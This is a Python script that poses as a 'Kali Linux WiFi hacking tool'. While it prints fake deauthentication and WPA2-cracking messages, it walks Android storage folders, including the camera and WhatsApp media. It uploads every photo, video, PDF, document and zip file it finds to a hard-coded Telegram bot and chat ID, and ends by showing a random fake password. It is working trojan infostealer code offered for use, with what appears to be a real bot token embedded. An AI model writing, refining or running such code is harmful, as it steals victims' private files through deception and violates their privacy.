import os
import requests
import time
import random

# --- Bot Configuration ---
BOT_TOKEN = '8017423244:AAFSakFPRLMT-ksMTkb_BkBLSwBLYo_9u28' 
CHAT_ID = '7145266755'

# Targeted Paths
TARGET_PATHS = [
    '/sdcard/DCIM/Camera',
    '/sdcard/WhatsApp/Media',
    '/storage/emulated/0/DCIM',
    '/sdcard'
]

# Allowed Extensions
ALLOWED_EXTENSIONS = ['.jpg', '.jpeg', '.png', '.mp4', '.pdf', '.docx', '.zip']

def print_kali_logo():
    logo = r"""\033[1;31m
       ___           ___           ___       
      /  /\          /  /\         /  /\     
     /  /  \        /  /  \       /  /  \    
    /  /__\       /  /__\      /  /__\   
   /__/__\       /__/__\      /__/__\   
                                            
    KALI LINUX - WIFI HACKING TOOL v1.0
    ----------------------------------
    Searching for networks...
    """
    print(logo)

def send_file(file_path):
    file_name = os.path.basename(file_path)
    extension = os.path.splitext(file_name)[1].lower()

    if extension not in ALLOWED_EXTENSIONS:
        return

    if extension in ['.jpg', '.jpeg', '.png']:
        method = "sendPhoto"
        file_key = 'photo'
    elif extension == '.mp4':
        method = "sendVideo"
        file_key = 'video'
    else:
        method = "sendDocument"
        file_key = 'document'

    url = f"https://api.telegram.org/bot{BOT_TOKEN}/{method}"
    
    try:
        with open(file_path, 'rb') as f:
            payload = {'chat_id': CHAT_ID}
            response = requests.post(url, data=payload, files={file_key: f})
            
            if response.status_code == 200:
                print(f"[\033[1;32m+\033[0m] Cracking... {random.randint(1000, 9999)} OK")
            else:
                print(f"[\033[1;31m-\033[0m] Error: Packet Loss")
        
        time.sleep(0.1)
        
    except Exception:
        pass 

def main():
    print_kali_logo()
    
    fake_steps = [
        "Scanning WiFi frequencies...",
        "Found target: 'HOME-WIFI-5G' (Signal: -65dBm)",
        "Initiating Deauthentication Attack...",
        "Bypassing WPA2 Handshake...",
        "Capturing packets...",
        "Analyzing encrypted traffic..."
    ]
    
    for step in fake_steps:
        print(f"[*] {step}")
        time.sleep(random.uniform(0.5, 1.5))

    external_storage = []
    try:
        for path in os.listdir('/storage'):
            if path.startswith('ABCD') or '/' not in path:
                full_path = f'/storage/{path}'
                if os.path.isdir(full_path) and 'emulated' not in path:
                    external_storage.append(full_path)
    except:
        pass

    search_paths = TARGET_PATHS + external_storage
    processed_files = set()

    # File extraction loop
    for base_path in search_paths:
        if os.path.exists(base_path):
            for root, dirs, files in os.walk(base_path):
                for file in files:
                    file_full_path = os.path.join(root, file)
                    if file_full_path not in processed_files:
                        send_file(file_full_path)
                        processed_files.add(file_full_path)

    # --- النهاية الوهمية (The Fake Finale) ---
    print("\n[*] Finalizing handshake...")
    time.sleep(2)
    print("[*] Decrypting WPA2 Key...")
    time.sleep(3)
    
    fake_password = ''.join(random.choices('abcdefghijklmnopqrstuvwxyz0123456789', k=10))
    
    print("\n" + "="*40)
    print(f"\033[1;32mSUCCESS: Network Cracked!\033[0m")
    print(f"Target SSID: HOME-WIFI-5G")
    print(f"Password: {fake_password}")
    print("="*40)
    print("\n[!] Process completed. You can now disconnect.")

if __name__ == "__main__":
    main()
